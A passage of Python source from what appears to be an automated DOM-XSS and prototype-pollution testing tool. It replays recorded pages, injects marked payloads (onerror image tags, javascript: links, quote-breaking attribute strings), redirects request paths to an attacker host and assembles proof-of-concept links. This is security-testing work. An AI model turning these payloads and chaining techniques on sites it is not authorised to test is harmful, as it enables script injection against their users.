        usual = {(b["directive"], b["blocked"]) for b in self.base.of("csp") if b["blocked"] not in ("inline", "eval", "")}
        return [b for b in got.of("csp") if (b["directive"], b["blocked"]) not in usual]

    async def closable(self, hits: list[Hit]) -> list[Hit]:
        """Of the values that land in an attribute, the ones that can do something there: end it with a quote (or a
        space, without quotes) that arrives as it is, or, for an address, be all of it.

        Most can't, so ask about many at once before trying payloads one by one."""
        import asyncio
        together: dict[str, list[Hit]] = {}
        for h in hits:          # two values in one address may replace each other; fields of an answer don't
            alone = h.source.niche not in ("api-field", "wording", "pushed", "storage")
            together.setdefault(f"{h.kind} {h.source.mark if alone else h.source.niche}", []).append(h)
        open_: list[Hit] = []

        async def ask(group):
            plan = Plan(click=True)
            for h in {h.source.mark: h for h in group}.values():
                if h.kind == "url":
                    h.source.put(plan, f"javascript:{h.source.mark}", True)
                else:
                    h.source.put(plan, f"{h.source.mark}'\" \x0c<zqi id={h.source.mark}>", False)
            got = await self.go(plan)
            there = {e["mark"] for e in got.of("sink")}
            lost = [h for h in group if h.source.mark not in there] if self.healthy(got) else group
            if len({h.source.mark for h in group}) > 1 and lost:       # someone else's text broke the page, or kept this one off it
                marks = sorted({h.source.mark for h in lost})
                first = set(marks[:(len(marks) + 1) // 2])
                await asyncio.gather(*(ask(part) for part in ([h for h in lost if h.source.mark in first], [h for h in lost if h.source.mark not in first]) if part))
                group = [h for h in group if h not in lost]
            for h in group:
                m = re.escape(h.source.mark)
                ends = {"'": rf"{m}'", '"': rf"{m}(?:'|&#0*39;|&#x0*27;|&apos;|\\'|%27)?\""}.get(h.event.get("quote", ""), rf"{m}\S{{0,14}}[ \x0c]")
                if any(e["mark"] == h.source.mark and e["name"] == h.sink and (e.get("start") and "javascript:" in e["near"] if h.kind == "url" else re.search(ends, e["near"])) for e in got.of("sink")):
                    open_.append(h)
        await asyncio.gather(*(ask(g[i:i + 40]) for g in together.values() for i in range(0, len(g), 40)))
        return open_

    async def prove(self) -> None:
        import asyncio

        async def judge(h: Hit):
            if h.kind == "request":
                return await self.traversal(h)
            if h.kind == "store" and h.sink == "cookie" and h.event.get("start") and h.source.niche != "storage":
                sig = self.describe(h, "reaches")       # the name is ours too, not only the value
                sig.niche, sig.title = "cookie-set", f"{h.source.label} can set any cookie on this site"
                return self.add(sig)
            if h.kind == "store":
                return self.add(self.describe(h, "saved"))
            if h.kind in ("css", "css-url", "header", "msg-target", "named"):
                return self.add(self.describe(h, "reaches"))
            if h.kind == "bridge":
                sig = self.describe(h, "reaches")
                sig.niche = "app-bridge"
                return self.add(sig)
            if h.kind == "html" and h.html in ("escaped", "encoded"):
                return self.add(self.describe(h, h.html))
            quote, spot = h.event.get("quote", ""), h.event.get("spot")
            ran, blocks = await self.attempt(h.source, h.kind, quote=quote)
            h.won = ran or ""
            if spot and not ran and not blocks and (h.kind != "url" or h.html == "encoded" or not h.event.get("start")):
                return              # escaped the right way for that place too; the write itself is already listed
            status = "runs" if ran else "raw" if h.html == "raw" and h.kind == "html" else "cleaned" if h.kind == "html" else "reaches"
            if not ran and blocks:      # something was blocked; it only matters if the payload runs without the policy
                ran, _ = await self.attempt(h.source, h.kind, csp=False, quote=quote)
                if spot and not ran:
                    return
                status = "csp" if ran else status
            if h.source.note.get("sandboxed") and not ran and not blocks:
                status = "lead"         # the check was fooled, but this page doesn't work without an origin
            if status == "reaches" and h.kind == "url" and (not h.event.get("start") or h.source.label.startswith(("path segment", "document.referrer"))):
                # Part of an address whose start someone else chose. Any relative link has the page's path in it, and a
                # referrer always starts with https://, so neither can become javascript:.
                status = "inside"
            sig = self.describe(h, status)
            if ran:
                sig.evidence["payload"] = ran.replace("__nxexec", "fetch" if h.event.get("worker") else "alert")
                when = self.fired.get((h.source.mark, ran), "")
                sig.evidence["fires"] = when
                if when.startswith("click on"):
                    sig.evidence["needs_step"] = when
                plan = Plan()
                h.source.put(plan, sig.evidence["payload"], h.kind in ("url", "script-url"))
                sig.poc = plan.link or plan.url
            if status == "csp":
                sig.evidence["blocked_by"] = sorted({b["directive"] for b in blocks})
            if status == "cleaned":
                if h.source.mark not in self.kept:
                    await self.survivors([h.source])
                sig.evidence["survives"] = self.kept[h.source.mark]
            self.add(sig)
        fresh = [k for k in self.hits if k not in self.judged]
        if fresh:
            before, known = self.rp.runs, set(self.signals)
            for key in fresh:
                h = self.hits[key]
                generic = h.sink in ("script request", "page text") and any(k[0] == key[0] and k[1] == key[1] and k != key for k in self.hits)
                own_key = h.kind == "store" and h.source.niche == "storage"
                if generic or own_key:
                    del self.hits[key]
            self.judged |= set(fresh)
            fresh = [k for k in fresh if k in self.hits]
            hits = [self.hits[k] for k in fresh]
            wording = [h for h in hits if h.source.niche == "wording" and h.kind == "html" and not h.event.get("spot") and h.html not in ("escaped", "encoded")]
            if len(wording) > 1:
                await self.ask_together(wording)
                await asyncio.gather(*(self.survivors(g) for g in self.wordings_cleaned(wording)))
            await asyncio.gather(*(judge(h) for h in hits if not h.event.get("spot") and h.html not in ("escaped", "encoded")))
            # A value that ran as plain HTML needs no second way in through the same write.
            done = {(h.source.mark, h.sink) for h in self.hits.values() if h.won}
            spots = [h for h in hits if h.event.get("spot") and (h.source.mark, h.event["via"]) not in done]
            unsure = [h for h in spots if h.kind == "attr" or h.kind == "url" and not h.event.get("start")]
            await asyncio.gather(*(judge(h) for h in [*(h for h in spots if h not in unsure), *(await self.closable(unsure) if unsure else [])]))
            done = {(h.source.mark, h.event["via"]) for h in spots if h.won}
            await asyncio.gather(*(judge(h) for h in hits if not h.event.get("spot") and h.html in ("escaped", "encoded") and (h.source.mark, h.sink) not in done))
            self.one_wording_entry()
            new = [s for i, s in self.signals.items() if i not in known]
            self.say(f"  {'  proving those':<34} {len(fresh):>5} tried  {self.rp.runs - before:>3} replays  {sum(s.status == 'runs' for s in new):>3} ran script")
            for s in new:
                if s.status in ("runs", "csp", "raw"):
                    self.say(f"    + [{s.id}] {s.status}: {s.title[:120]}")

    def line_of(self, place: tuple[str, str]) -> tuple[str, str]:
        """The same place in every replay. In the page's own HTML the column moves with the length of what we plant before it."""
        name, line = place
        return name, line.rpartition(":")[0] if self.rec.url.split("?")[0].split("#")[0] + ":" in line else line

    def apart(self, marks: list[str], size: int = 40) -> list[list[str]]:
        """Groups to ask at once. Strings the page joins into one piece of HTML never share a group."""
        groups: list[tuple[list[str], set]] = []
        for m in marks:
            crowd = self.crowded.get(m, set())
            group, taken = next((g for g in groups if len(g[0]) < size and not g[1] & crowd), ([], set()))
            if not group:
                groups.append((group, taken))
            group.append(m)
            taken |= crowd
        return [group for group, _ in groups]

    def answers_for(self, got: Result, mark: str) -> bool:
        """Whether a page that many strings share says what this one does by itself. Only if nothing broke, it got to every
        place it gets to, and nobody else's text was in the same piece of HTML. If not, a neighbour may have made the difference."""
        mine = [e for e in got.of("sink") if e["mark"] == mark and not e.get("spot")]
        usual, now = (Counter(map(self.line_of, places)) for places in (self.places.get(mark, {("?", "")}), {place_of(e) for e in mine}))
        return self.healthy(got) and usual <= now and not any(e.get("among") for e in mine)

    async def ask_together(self, hits: list[Hit], csp: bool = True) -> None:
        """Put one payload in many strings of the site's own wording at once. Each has its own mark, so each gets its own answer.

        ``attempt`` finds the answers in ``self.asked``. A string the shared page can't speak for is asked again with fewer
        neighbours, in the end with none. Of the ones that ran through the same lines of code, one has to do it alone too."""
        import asyncio
        strings = {h.source.mark: h.source for h in hits}
        blocks: dict[str, list[dict]] = {m: [] for m in strings}
        won: dict[str, str] = {}
        solo: set[str] = set()

        async def ask(group: list[str], n: int, ran: list[str]) -> None:
            plan = Plan(click=True, csp=csp)
            for m in group:
                strings[m].put(plan, payloads("html", m)[n], False)
            got = await self.go(plan)
            lost = [m for m in group if not self.answers_for(got, m)] if len(group) > 1 else []
            for m in group:
                if m in lost:
                    continue
                if self.it_ran(got, strings[m], payloads("html", m)[n]):
                    ran.append(m)
                else:
                    blocks[m] += self.new_blocks(got)
            half = (len(lost) + 1) // 2
            parts = [part for part in (lost[:half], lost[half:]) if part]
            solo.update(m for part in parts if len(part) == 1 for m in part)
            await asyncio.gather(*(ask(part, n, ran) for part in parts))

        async def confirm(alike: list[str], n: int) -> None:
            first, *rest = sorted(alike, key=lambda m: (not strings[m].note.get("gap"), strings[m].label))
            sure: list[str] = []
            await ask([first], n, sure)
            if not sure:
                await asyncio.gather(*(ask([m], n, sure) for m in rest))
            won.update((m, payloads("html", m)[n]) for m in (sure + rest if first in sure else sure))
        for n in range(len(payloads("html", ""))):
            open_, ran = [m for m in strings if m not in won], []
            await asyncio.gather(*(ask(g, n, ran) for g in [*self.apart([m for m in open_ if m not in solo]), *([m] for m in open_ if m in solo)]))
            alike: dict[frozenset, list[str]] = {}
            for m in ran:
                alike.setdefault(frozenset(self.places.get(m, ())), []).append(m)
            await asyncio.gather(*(confirm(ms, n) for ms in alike.values()))
        self.asked |= {(m, csp): (won.get(m), blocks[m]) for m in strings}
        held = [h for h in hits if blocks[h.source.mark] and h.source.mark not in won]
        if csp and held:
            await self.ask_together(held, csp=False)

    def one_wording_entry(self) -> None:
        """The site's own wording that ends the same way in the same kind of sink is one thing to look into. Every string is in it."""
        alike: dict[tuple, list[Signal]] = {}
        for key, s in list(self.signals.items()):
            if s.evidence.pop("wording", None):
                alike.setdefault((s.niche, s.sink, s.status, json.dumps(s.evidence.get("survives"))), []).append(self.signals.pop(key))
        for found in alike.values():
            best = min(found, key=lambda s: (not s.evidence.get("gap"), s.source))      # a sentence with a gap is the better one to look at
            gaps = {s.source: s.evidence.pop("gap") for s in found if s.evidence.get("gap")}
            best.evidence |= {"strings": [*gaps, *sorted(s.source for s in found if s.source not in gaps)], "gaps": gaps}
            if len(found) > 1:
                best.title = best.title.replace(best.source, "the site's own wording")
                best.evidence["also"] = f"{len(found)} strings end up like this" + (f", {len(gaps)} with a gap for a value: " + "; ".join(list(gaps.values())[:3]) if gaps else ", and we saw no gap for a value in them")
            self.signals[best.id] = best

    def wordings_cleaned(self, hits: list[Hit]) -> list[list[Source]]:
        """The strings no payload ran in although HTML gets there, in groups that can share a page."""
        left = {h.source.mark: h.source for h in hits if h.html != "raw" and not any(self.asked.get((h.source.mark, csp), ("",))[0] for csp in (True, False))}
        return [[left[m] for m in group] for group in self.apart(list(left))]

    async def survivors(self, sources: list[Source]) -> None:
        """What the page's cleaner lets through, for each of these. Measured rather than assumed, so it goes in ``self.kept``."""
        import asyncio
        tags = ["b", "a", "img", "form", "input", "button", "svg", "math", "style", "iframe", "details", "template", "video", "zq-el", "base", "meta"]
        plan = Plan()
        for n, s in enumerate(sources):
            extra = f' id=zqid name=zqname class=zqclass style="color:red" data-zqkeep=zqk{n} data-zq=1 x-on:click=1 onclick=1 href="https://zq.invalid/" src="https://zq.invalid/"'
            s.put(plan, s.mark + "".join(f"<{t} title=zqk{n}{extra}></{t}>" for t in tags), True)
        got = await self.go(plan)
        lost = [s for s in sources if not self.answers_for(got, s.mark)] if len(sources) > 1 else []
        for n, s in enumerate(sources):
            if s not in lost:
                self.kept[s.mark] = {t: [a for a in names if a != "title"] for t, names in (got.final.get("kept") or {}).get(str(n), {}).items()}
        half = (len(lost) + 1) // 2
        await asyncio.gather(*(self.survivors(part) for part in (lost[:half], lost[half:]) if part))

    async def traversal(self, h: Hit) -> None:
        plain, host = urlsplit(h.event["url"]).path, h.event.get("host")
        # A page that drops the first character ("#/x" read as "x") leaves the mark without its z.
        prefix = plain.partition(h.source.mark[1:])[0].removesuffix("z").rstrip("/")
        escaped = []
        for text, how in () if host else ((f"../../{h.source.mark}", "../"), (f"..%2f..%2f{h.source.mark}", "..%2f"), (f"..\\..\\{h.source.mark}", "..\\")):
            plan = Plan()
            h.source.put(plan, text, True)
            got = await self.go(plan)
            for r in got.requests:
                path = urlsplit(r["url"]).path
                if r["mark"] == h.source.mark and r["type"] in ("fetch", "xhr") and prefix and not path.startswith(prefix):
                    escaped.append(how)
                    break
        article, best = "an" if h.sink[0] in "AEIOUX" else "a", None
        for text in (*((f"{ATTACKER}/{h.source.mark}", f"{ATTACKER}/{h.source.mark}?") if host else ()), f"https://{ATTACKER}/{h.source.mark}", f"//{ATTACKER}/{h.source.mark}"):
            plan = Plan(click=True, attacker_json=prefix)
            h.source.put(plan, text, True)
            got = await self.go(plan)
            if any(r["mark"] == h.source.mark and (urlsplit(r["url"]).hostname or "").endswith(ATTACKER) for r in got.requests):
                ran = any(e["mark"] == h.source.mark for e in got.of("exec"))
                best = Signal("path-traversal", f"{h.source.label} picks the server {article} {h.sink} request goes to" + (", and its answer is drawn as HTML" if ran else ""),
                                "runs" if ran else "reaches", self.where, h.source.label, f"{h.sink} host",
                                {"request": f"{h.sink} {h.event['url']}", "payload": text, "prefix": prefix, "stack": h.event.get("stack", "")}, poc=plan.url)
                if ran:
                    break
        if best:
            return self.add(best)
        if host:        # it lands in the host name, but something there keeps it from being ours
            return self.add(self.describe(h, "encoded"))
        answer = await self.steered(h) if escaped else {}
        sig = Signal("path-traversal", f"{h.source.label} sets the path of a {h.sink} request" + (f", and {' or '.join(escaped)} climbs out of it" if escaped else ""),
                     "reaches" if escaped else "encoded", self.where, h.source.label, h.sink,
                     {"request": f"{h.sink} {h.event['url']}", "climbs_with": escaped, "prefix": prefix, "answer": answer, "stack": h.event.get("stack", "")})
        self.add(sig)

    async def steered(self, h: Hit) -> dict[str, str]:
        """The link picks which address answers. What would that answer have to hold to run script here?"""
        import asyncio
        mark = h.source.mark

        def steer(body, kind: str, traps: list[str]) -> Plan:
            plan = Plan(click=True, traps=traps, steer=(mark[1:], body if isinstance(body, str) else json.dumps(body), kind))
            h.source.put(plan, mark, True)
            return plan

        async def read(blank: dict) -> set[str]:
            got = await self.trapped(lambda t: steer(blank, "application/json", t), self.words(), await self.go(steer(blank, "application/json", [])))
            names = {e["name"].partition("|")[2] for g in got for e in g.of("learn") if e["what"] == "answer" and e["name"].startswith("steered|")}
            return {n for n in names if n and n.rsplit(".", 1)[-1] not in LISTY}
        outer = await read({"zqblank": "steered|"})
        inner = await read({"zqblank": "steered|", **{p: {"zqblank": f"steered|{p}."} for p in outer}}) if outer else set()
        code = "\n".join([self.rec.document.text, *self.rec.scripts().values()])
        named = [n for n in UNTRAPPED_FIELDS if re.search(rf"[.\[{{,]\s*[\"']?{n}\b", code)]
        holders = {"", *(p.rsplit(".", 1)[0] + "." for p in inner if "." in p)}
        fields = sorted(outer | inner | {holder + n for holder in holders for n in named})
        html, script = f"<img src=x onerror=__nxexec('{mark}')>", f"__nxexec('{mark}')"
        tries = [(f"`{p}`", with_field({}, p, text), "application/json", how) for p in fields
                 for text, how in ((html, "is written as HTML, and script in it runs"), (f"javascript:{script}", "is followed as a link, and javascript: runs"))]
        tries += [("the whole answer, if it says it is JavaScript,", script, "text/javascript", "is run as code"), ("the whole answer, if it says it is HTML,", html, "text/html", "is written into the page, and script in it runs")]
        got = await asyncio.gather(*(self.go(steer(body, kind, [])) for _, body, kind, _ in tries))
        return {what: how for (what, _, _, how), g in zip(tries, got) if any(e["mark"] == mark for e in g.of("exec"))}

    def describe(self, h: Hit, status: str) -> Signal:
        e, s = h.event, h.source
        spot = e.get("spot")
        niche = "clean-then-edit" if e.get("edited") or s.note.get("edited") else "template" if h.kind == "template" else "wrong-escape" if spot and h.html != "raw" or spot and h.kind == "html" else s.niche
        verb = {"html": "is written as HTML", "js": "is run as code", "url": "becomes a link or address", "script-url": "picks a script to load" if e.get("start", True) else "becomes part of a script's address",
                "request": f"is part of the server name a {h.sink} request could go to",
                "css": "is written as CSS", "css-url": "picks a stylesheet", "header": "adds headers to the page's own requests", "msg-target": "picks which site may read this page's messages",
                "bridge": f"is handed to the app around the page through {h.sink}", "named": f"is passed to {h.sink}", "store": "is saved in the browser", "template": "is evaluated as a template", "attr": ""}[h.kind]
        if spot:
            verb = f"lands in {spot}" + {"js": ", which is code", "url": ", which is an address", "html": ", which reads escaped text back into HTML", "attr": " and can end it",
                                         "script-url": ", which loads a script"}.get(h.kind, "")
        note = {k: v for k, v in s.note.items() if v} | ({"wording": True} if s.niche == "wording" else {})
        ev = {"near": e.get("near", ""), "stack": e.get("stack", ""), **note}
        if e.get("worker"):
            ev["in_worker"] = "it runs in a worker: no alert() and no page to change there, but fetch() goes out from this site with the visitor's cookies"
        if e.get("edited"):
            ev["edited"] = e["edited"]
        if e.get("stage") not in (None, "load"):
            ev["needs_step"] = f"{e['stage']} on {e['press']}" if e["stage"] == "click" and e.get("press") else e["stage"]
        if note.get("crash"):       # it only worked with names hidden from loops, which a link can't do
            status = "crash"
        if note.get("guarded") and status in ("runs", "csp", "raw", "reaches"):
            status = "lead"
        on = note.get("read_on")
        name = s.label if s.niche != "proto-gadget" else f"unset {on}.{s.label}" if on in ("window", "document") else f"unset {s.label!r} of an element" if on else f"unset option {s.label!r}"
        return Signal(niche, f"{name} {verb}", status, self.where, s.label, h.sink, ev)

    def add_writers(self) -> None:
        for w in self.writers:
            self.add(Signal("proto-writer", f"{w.how} sets Object.prototype" + (" (numeric names only)" if w.numeric else ""),
                            "lead" if w.note.get("guarded") else "reaches", self.where, w.how, "Object.prototype",
                            {"stack": w.event.get("stack", ""), "numeric_only": w.numeric, "also_accepts": w.also, "needs_word": w.needs, **w.note}))

    async def chains(self) -> None:
        """Put halves together and run them: every way to pollute with every option gadget."""
        import asyncio
        # Easiest for an attacker first: a link or message, then markup, storage, saved data.
        order = ("one-click", "html-injection", "cookie-write", "own-account")
        writers = sorted((w for w in self.writers if not w.numeric and not w.note.get("guarded")), key=lambda w: order.index(w.needs))
        gadgets = {h.source.label: h for h in sorted(self.hits.values(), key=lambda h: (bool(h.won), h.kind != "html"))
                   if h.source.niche == "proto-gadget" and not h.source.note.get("crash") and h.kind in ("html", "js", "url", "script-url", "attr") and (h.won or not h.event.get("spot"))}

        async def join(h):
            for w in writers:
                for text in dict.fromkeys([*filter(None, [h.won]), *payloads(h.kind, h.source.mark, h.event.get("quote", ""))]):
                    plan = Plan(click=True)
                    w.put(plan, h.source.label, text)
                    got = await self.go(plan)
                    if when := fired(got, h.source.mark):
                        self.add(Signal("proto-chain", f"{spelled_name(w.how, h.source.label)} runs script through {h.source.label!r} and {h.sink}", "runs", self.where,
                                        h.source.label, h.sink, {"stack": h.event.get("stack", ""), "needs_word": w.needs, "fires": when, **({"needs_step": when} if when.startswith("click on") else {}), "payload": text.replace("__nxexec", "alert"),
                                                                 **({**w.note, "shape": plan.send["data"].replace("__nxexec", "alert")} if plan.send else {})},
                                        poc=plan.url.replace("__nxexec", "alert") if plan.url else None))
                        return
        await asyncio.gather(*(join(h) for h in gadgets.values()))

    def combine(self) -> None:
        """Say which signals complete each other on this page."""
        same: dict[tuple, list[Signal]] = {}
        for s in self.signals.values():
            if s.niche == "path-traversal" and s.evidence.get("climbs_with"):
                same.setdefault((s.sink, s.evidence["prefix"].rstrip("/"), top(s.evidence.get("stack", ""))), []).append(s)
        for twins in same.values():     # "#..." and "#/..." reaching one request is one lead
            best, *rest = sorted(twins, key=lambda s: -len(s.evidence["answer"]))
            if rest:
                best.evidence["also_accepts"] = [s.source for s in rest]
                for s in rest:
                    self.signals = {k: v for k, v in self.signals.items() if v is not s}
        writers = [s for s in self.signals.values() if s.niche == "proto-writer"]
        if not writers:     # plain HTML can fake the same global, and that needs less. One lead, not two
            faked = {s.source: s for s in self.signals.values() if s.niche == "clobber"}
            for key, s in list(self.signals.items()):
                twin = faked.get(f"{s.evidence.get('read_on')}.{s.source}") if s.niche == "proto-gadget" else None
                if twin and STEP[twin.status] <= STEP[s.status]:
                    twin.evidence["also"] = "prototype pollution can supply this name too"
                    del self.signals[key]
        inject = [s for s in self.signals.values() if s.niche in ("api-field", "wording", "pushed", "url-value", "message", "storage") and s.status in ("cleaned", "csp", "raw") and "HTML" in s.title]
        for s in self.signals.values():
            s.combines = []
            if s.niche == "path-traversal":
                for o in self.signals.values():
                    if o.niche in ("api-field", "wording", "pushed") and o.status in ("runs", "csp", "raw") and any(
                            field.startswith(s.sink + " ") and urlsplit(field.split(" ")[1]).path.startswith(s.evidence["prefix"] or "/")
                            for field in o.evidence.get("strings") or [o.source]):
                        s.combines.append(f"{o.id}: that response's field is drawn as HTML, so JSON you control completes it")
            if s.niche == "storage" and s.status in ("runs", "csp", "raw", "reaches"):
                item = re.match(r"(local|session)Storage\['(.+?)'\]", s.source)
                for o in self.signals.values():
                    if item and o.status == "saved" and o.sink == f"{item.group(1)}Storage.{item.group(2)}":
                        s.combines.append(f"{o.id}: {o.source} is what gets saved there, so a link may be enough")
            if s.niche == "proto-gadget":    # a numeric-only writer can only set numeric names
                fits = [w for w in writers if w.status != "lead" and not w.evidence.get("lists_only") and (not w.evidence.get("numeric_only") or s.source.isdigit())]
                s.combines += [f"{w.id}: {w.title}" for w in fits[:2]]
            if s.niche in ("clobber", "markup-gadget"):
                wanted = {"id", "name"} if s.niche == "clobber" else {"class", "data-zqkeep"}
                for i in inject:
                    kept = {a for names in (i.evidence.get("survives") or {}).values() for a in names}
                    if i.status != "cleaned" or wanted & kept:
                        s.combines.append(f"{i.id}: {i.source} can plant this markup on the same page")

    def page_facts(self) -> None:
        for e in {x["name"]: x for x in self.base.of("tt") if x["open"]}.values():
            self.add(Signal("open-policy", f"policy {e['name']!r} returns its input unchanged ({', '.join(e['open'])})", "lead", self.where, e["name"], "", {"stack": e["stack"]}))
        for e in self.base.of("worker"):
            if "?" in e["url"]:
                self.add(Signal("worker", f"worker registered with a query: {e['url'][:120]}", "lead", self.where, e["url"].split("?")[0]))
        stacks = {k: v for k, v in (self.base.final.get("stacks") or {}).items() if v}
        self.stats["libraries"] = stacks
        for name in ("htmx", "alpine", "angular", "vue"):
            if name in stacks:
                self.add(Signal("framework-attrs", f"{name} {stacks[name] if stacks[name] is not True else ''} is on the page".replace("  ", " "), "lead", self.where, name))

    # ------------------------------------------------------------------ questions and experiments
    def questions(self) -> list[str]:
        """Things this page raised that no detector can answer. These are places to begin."""
        out = []
        hidden = [n for n in self.learned.get("param", {}) if n not in ("zqseed", "zqpolluted", "7331") and not any(n + "=" in e.url for e in self.rec.entries)]
        if hidden:
            out.append(f"The page reads parameters nothing links to: {', '.join(hidden[:12])}" + (f" and {len(hidden) - 12} more" if len(hidden) > 12 else "")
                       + ". What does each one switch on?")
        reached = {s.evidence.get("handler") for s in self.signals.values() if s.niche == "message" and s.status != "lead"}
        for i, h in self.handlers.items():
            if h.get("stack", "") in reached:
                continue
            hosts = [w for w in self.near_literals(h["src"]) if re.fullmatch(r"https?://[\w*.-]+/?|[\w*.-]+\.(?:com|net|org|io|co|app|dev|ai|cloud|tv|gg|me|xyz|shop|site|co\.\w\w)", w)]
            if ".origin" in h["src"] and hosts:
                out.append(f"Message handler {i} trusts {', '.join(hosts[:4])}. Can you run script on any of those, or register a lapsed one?")
        for url in dict.fromkeys(self.frames_missed):
            out.append(f"A frame in this page, {url[:160]}, was not tested. Hunt that address by itself." if url.startswith("http") else
                       f"A frame that script builds ({url[:60]}) has its own message handler that was not tested. Read its code: what does it accept, and from whom?")
        more = self.own_links()
        if more:
            out.append(f"This page links to itself with parameters this recording didn't have: {', '.join(more[:3])}. A value the server prints into a script only shows up there, so record that address too.")
        silent = [n for n, v in parse_qsl(urlsplit(self.rec.url).query) if len(v) < 5 and any(script for _, script in printed(self.rec.document.text, v))]
        if silent:
            out.append(f"The values of {', '.join(silent[:5])} are too short to follow through the server's HTML. Record the page again with summerdeal in each.")
        writers = [s for s in self.signals.values() if s.niche == "proto-writer"]
        gadgets = [s for s in self.signals.values() if s.niche == "proto-gadget" and s.status in ("runs", "csp", "raw", "reaches")]
        numeric = [w for w in writers if w.evidence.get("numeric_only")]
        if numeric and len(numeric) == len(writers) and gadgets:
            out.append(f"{numeric[0].source} only sets numeric names, and the {len(gadgets)} unset options found here have ordinary names. Does any page with this parser read a missing list item, like rows[3]?")
        if self.locked:
            e = next(iter(self.locked.values()))
            out.append(f"A link would pollute this page ({top(e['stack'])}), but it {'runs Object.' + self.lock['how'] + '(Object.prototype) first (' + top(self.lock['stack']) + ')' if self.lock else 'locks Object.prototype first'}. "
                       "Which other page of this site loads the same parser without that line? Names that exist already (constructor, toString, hasOwnProperty) can still be overwritten, unless it is frozen.")
        if writers and not gadgets:
            read = self.options_read()
            crash = [s for s in self.signals.values() if s.status == "crash"]
            out.append("This page can be polluted" + (f", and {crash[0].source!r} would reach {crash[0].sink}, but the page crashes first. Which route or button gets there without running that line?" if crash
                       else f" and reads {len(read)} unset options, but none reached a sink here: " + ", ".join(f"{r['name']} ({r['at'] or 'line unknown'})" for r in read[:5])
                       + ". Read those lines: which one needs a click, a role or a value this recording didn't have?" if read
                       else ", but this recording read no unset option at all. Record it again with a menu, dialog or other view open, and try other pages that load the same parser file."))
        if gadgets and not writers:
            out.append(f"{len(gadgets)} unset options reach a sink here, with no polluting link. Does anything deep-merge saved settings, imported JSON or a message?")
        cleaned = [s for s in self.signals.values() if s.status == "cleaned" and s.evidence.get("survives")]
        for s in cleaned[:3]:
            kept = sorted({a for v in s.evidence["survives"].values() for a in v})
            out.append(f"{s.source} is cleaned but keeps <{', '.join(sorted(s.evidence['survives']))}> with {', '.join(kept) or 'no attributes'}. What on any page reads those attributes?")
        if self.learned.get("event", {}).keys() & {"paste", "drop"}:
            out.append("The page has its own paste or drop code. Is pasted content also saved, so others see it?")
        if self.unanswered:
            out.append(f"{len(self.unanswered)} requests had no recorded answer. Same-site calls got one we made up. Open those views in the browser and record again: "
                       + ", ".join(k.split("?")[0][:90] for k, _ in self.unanswered.most_common(3)))
        for a, b in (("escaped", "written as HTML but escaped first"), ("encoded", "written as HTML while still percent-encoded")):
            some = [s.source for s in self.signals.values() if s.status == a and "HTML" in s.title]
            if some:
                out.append(f"{b[0].upper() + b[1:]}: {', '.join(some[:4])}. Does another page, email or export show the same value without that step?")
        return out

    def own_links(self) -> list[str]:
        """Links in the page to the page itself, with parameters we didn't have when it was recorded."""
        here, out = urlsplit(self.rec.url), {}
        had = set(dict(parse_qsl(here.query, keep_blank_values=True)))
        folder = lambda path: re.sub(r"(?:index\.\w+)?$", "", path)  # noqa: E731
        for href in re.findall(r"<a\b[^>]*\bhref=[\"']?([^\"'\s>]+)", self.rec.document.text, re.I):
            to = urlsplit(urljoin(self.rec.url, htmllib.unescape(href)))
            if to.netloc == here.netloc and folder(to.path) == folder(here.path) and set(dict(parse_qsl(to.query))) - had:
                out.setdefault(tuple(sorted(dict(parse_qsl(to.query)))), to.geturl()[:200])
        return list(out.values())

    async def source_named(self, label: str) -> Source:
        """Rebuild one source from its label, for a hand-written payload."""
        await self.learn()
        name = re.fullmatch(r"[?#](.+)=", label)
        if name:        # it may have been a guess, which learn() doesn't repeat
            self.learned.setdefault("param", {}).setdefault(name.group(1), {"t": "learn", "what": "param", "name": name.group(1), "guessed": True})
        for _what, group, _chunk in self.url_sources():
            pass
        for group in self.field_sources():
            pass
        self.option_sources()
        if "." in label and re.fullmatch(r"[\w$.-]+", label):       # an option inside an option
            self.learned.setdefault("deep", {}).setdefault(label, {})
            self.option_sources(deep=True)
        self.storage_sources()
        shapes = self.shapes()
        self.markup_sources(shapes)
        if label.startswith(("window.", "document.")) and label not in ("window.name", "document.referrer"):
            where, _, rest = label.partition(".")
            self.clobber_sources([rest], document=where == "document")
        if label in ("window.name", "document.referrer", "pasted HTML", "chosen file's name", "text typed into the page"):
            put = {"window.name": lambda p, t, _r: setattr(p, "window_name", t),
                   "document.referrer": lambda p, t, _r: setattr(p, "referrer", f"https://{ATTACKER}/" + quote(t, safe=KEEP["path"] + "/")),
                   "text typed into the page": lambda p, t, _r: setattr(p, "typed", t),
                   "pasted HTML": lambda p, t, _r: setattr(p, "paste", t),
                   "chosen file's name": lambda p, t, _r: setattr(p, "filename", t)}[label]
            self.source("n", "url-value", label, put)
        hit = next((s for s in self.sources.values() if label in (s.label, private.text(s.label))), None)
        if hit is None:
            raise LookupError(f"nothing called {label!r} on this page now")
        return hit

    async def experiment(self, sig_source: str, evidence: dict, payload: str, csp: bool = True, name: str = "") -> dict:
        """Run one payload of the agent's own in the replay and say exactly what happened."""
        if sig_source.startswith("message to handler"):
            await self.learn()
            number = int(sig_source.rsplit(" ", 1)[1])
            if "spec" not in evidence:
                raise LookupError("this one merges a message into an object. Use --name with the option to set, on the signal that names it")
            plan = Plan(csp=csp, watched=bool(evidence.get("handed")), sandboxed=evidence["seat"] == "sandbox", send={"via": evidence.get("via"), "handler": number, "mode": evidence["as"], "origin": evidence["sent_from"], "seat": evidence["seat"],
                                       "spec": evidence["spec"], "mark": evidence["mark"], "text": payload, "times": evidence.get("times") or 1})
        elif "NAME" in sig_source:      # a way to pollute: it needs the option to set as well
            await self.learn()
            if not name:
                raise LookupError("this one is a way to set an option, so say which with --name. This page looks for: "
                                  + (", ".join(r["name"] for r in self.options_read()[:15]) or "none that we saw"))
            plan = Plan(click=True, csp=csp)
            if sig_source[0] in "#?":
                lead, shape = re.fullmatch(r"(.*?)((?:__proto__|constructor)[.\[].*)=V", sig_source).groups()
                plan.url = self.spelled(lead, f"{spelled_name(shape, name)}={quote(payload, safe='')}")
            else:
                plan.pollute = [(name, payload)]
        else:
            s = await self.source_named(sig_source)
            plan = Plan(click=True, csp=csp)
            s.put(plan, payload, True)
        plan.watch = payload[:14]
        if evidence.get("in_app"):
            plan.bridge = list(self.bridges())
        got = await self.go(plan)
        return {"payload": payload, "ran": bool(got.of("exec")), "failed": got.failed,
                "link": plan.link or plan.url, "message": next((e["data"] for e in got.of("sent")), None),
                "sinks": [{k: e[k] for k in ("name", "near", "stack") if k in e} for e in got.of("sink")],
                "csp_blocked": [{"directive": e["directive"], "blocked": e["blocked"]} for e in self.new_blocks(got)],
